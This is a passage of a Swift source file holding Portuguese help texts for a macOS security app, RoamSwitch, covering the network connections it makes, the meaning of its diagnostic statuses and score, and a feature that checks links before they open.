                  - A verificação manual de ligações (só quando a executa: um pedido HEAD para o URL introduzido e para os destinos dos seus redirecionamentos; para um endereço de e-mail, também consultas DNS dos registos MX, SPF e DMARC do domínio; nada é enviado para uma API de análise nem para o programador)
                  - A ferramenta MCP `audit_url_safety`, só se ativar as suas verificações de rede na janela de verificação de ligações (desativado por predefinição): os mesmos pedidos HEAD e consultas DNS da verificação manual, para ligações entregues por uma IA, nunca para um endereço interno
                  - Um pedido HEAD a um serviço de encurtamento quando se abre uma ligação curta (22 nomes) com «Verificar um link antes de o abrir» (Pro, desativado por predefinição): só lê o destino, nunca se liga a essa página, não regista o URL nem o destino e não envia nada ao programador
                  - As descargas da lista de ameaças da Proteção de links, dos mapas de CVE de pacotes, e dos mapas de CVE de vulnerabilidades (a lista todos os dias, os mapas aproximadamente uma vez por semana; apenas em receção, verificados por assinatura, sem enviar identificadores; a atualização automática da Proteção de links pode ser desligada)
                  - O tráfego normal para os fornecedores de VPN e DNS seguro que configurar
                  - As sondas não destrutivas da verificação ativa de vulnerabilidades para 127.0.0.1 (este próprio Mac)
                  - A verificação de assinaturas npm (opcional, apenas Pro) contacta registry.npmjs.org quando é executada
                • Não existe em nenhum lugar do código telemetria nem recolha de utilização. Até o lembrete de aprovação do auxiliar funciona apenas a partir de uma contagem no dispositivo.
                • Verificação dos dados descarregados: o feed de ameaças, os mapas de CVE e as regras web só são usados depois de verificado o seu manifesto assinado. Não se usa um manifesto datado de há mais de 60 dias ou de mais de um dia no futuro, nem uma versão mais antiga do que a instalada. A chave de assinatura pode ser trocada e revogada através do manifesto, e não se aceita uma assinatura feita com uma chave revogada ou expirada. O auxiliar com privilégios volta a verificar a lista de ligações com o seu próprio estado. Estas verificações não enviam nada.
                """,
                recommendation: "É seguro de usar em ambientes empresariais altamente confidenciais e configurações de desenvolvimento pessoais sem se preocupar com fugas de dados."
            ),
            LocalizedEntry(
                id: "feat_diagnostic_statuses",
                title: "Estados dos itens do diagnóstico (aprovado, reprovado, inconclusivo, não aplicável) e o significado da pontuação",
                summary: "Cada item do diagnóstico de segurança está aprovado, reprovado (a corrigir), inconclusivo ou não aplicável. Os inconclusivos e os não aplicáveis não contam como aprovados nem como reprovados e não entram na pontuação. A pontuação é a proporção de itens aprovados entre os que foi possível avaliar.",
                details: """
                • Aprovado significa que o padrão é cumprido; reprovado significa que não é, e traz um conselho de melhoria.
                • Inconclusivo significa que não foi possível emitir um juízo fiável neste Mac; não é uma falha. O motivo é dado por um código independente do idioma (`inconclusiveReason` em get_security_report, `reason` em verify_security_findings). helper_unavailable: o assistente com privilégios não está ligado, pelo que um item que exige root, como a auditoria de sudoers, não pode ser lido. location_unavailable: a leitura do Wi-Fi exige a permissão de localização. gateway_unknown e no_baseline: a verificação ARP não tem gateway predefinido ou não tem uma referência fiável com que comparar. tool_failed: falhou um comando usado na verificação (a lista de portas abertas, por exemplo). not_verifiable: a definição não tem a forma padrão e não se pode dizer se está ativada ou desativada (uma configuração SIP personalizada, por exemplo). not_measured: ainda não medido.
                • Não aplicável significa que o item não se aplica nesta situação (uma proteção desativada de propósito numa rede de confiança, por exemplo).
                • Pontuação = itens aprovados ÷ itens avaliados (aprovados + reprovados), mais as proteções que a predefinição das definições ativa. Os itens que não foi possível ler não aparecem na pontuação; reduza primeiro os inconclusivos antes de ler a pontuação.
                """,
                recommendation: "Elimine a causa que o código de motivo indica: ligue o assistente com privilégios, conceda ao RoamSwitch a permissão de localização para ler o Wi-Fi e atualize o diagnóstico. Com o MCP, passe checkIds a verify_security_findings para reavaliar só esses itens."
            ),
            LocalizedEntry(
                id: "feat_open_url_check",
                title: "Verificação antes de abrir um link (muda o navegador Web predefinido) (Pro)",
                summary: "Um link clicado em qualquer aplicação (correio, PDF, chat) é verificado com o URL completo, caminho e consulta incluídos, antes de o navegador o abrir. Só um link suspeito mostra antes uma janela; os outros seguem logo para o navegador que era o predefinido. Desativado por predefinição.",
                details: """
                • Ao ativar, o RoamSwitch passa a ser o navegador Web predefinido (o macOS pede confirmação). O navegador anterior é memorizado e restaurado ao desativar.
                • A análise é a do verificador manual de links (a lista de ameaças deste Mac, uma imitação de uma marca conhecida, um subdomínio enganador, um domínio de topo arriscado). Com os mesmos veredictos da proteção de links (permitir, avisar, bloquear), só um link com aviso ou bloqueio mostra uma janela. A resposta predefinida é «Não abrir».
                • Sem Pro (uma licença expirada, por exemplo) nada é perguntado e todos os links seguem para o navegador anterior.
                • Uma ligação em que a análise não encontra nada é também comparada com a lista de caminhos deste Mac (URL completos de páginas de phishing). A comparação só lê um ficheiro local.
                • Para uma ligação curta (22 nomes), um pedido HEAD ao serviço de encurtamento lê o destino, e é essa página que é avaliada. Se estiver assinalada, o primeiro motivo na janela indica o seu anfitrião. Se o destino não for conhecido (sem ligação, um serviço que não responde com um redirecionamento), a ligação curta é avaliada como antes.
                • O texto de um correio não é lido, e uma ligação que uma app abre no seu navegador integrado não é visível. A única ligação de rede é esse pedido HEAD a um serviço de encurtamento para uma ligação curta: nunca se liga à página de destino, não regista o URL nem o destino e não envia nada ao programador. As outras ligações não causam nenhuma ligação de rede.
                """,
                recommendation: "Ative ou desative em «Verificar um link antes de o abrir (Pro)…» no menu Proteção contra malware. Também pode escolher você mesmo o navegador Web predefinido em Definições do Sistema > Secretária e Dock. Uma predefinição não altera esta definição por si."
            ),
        ]
    }
}
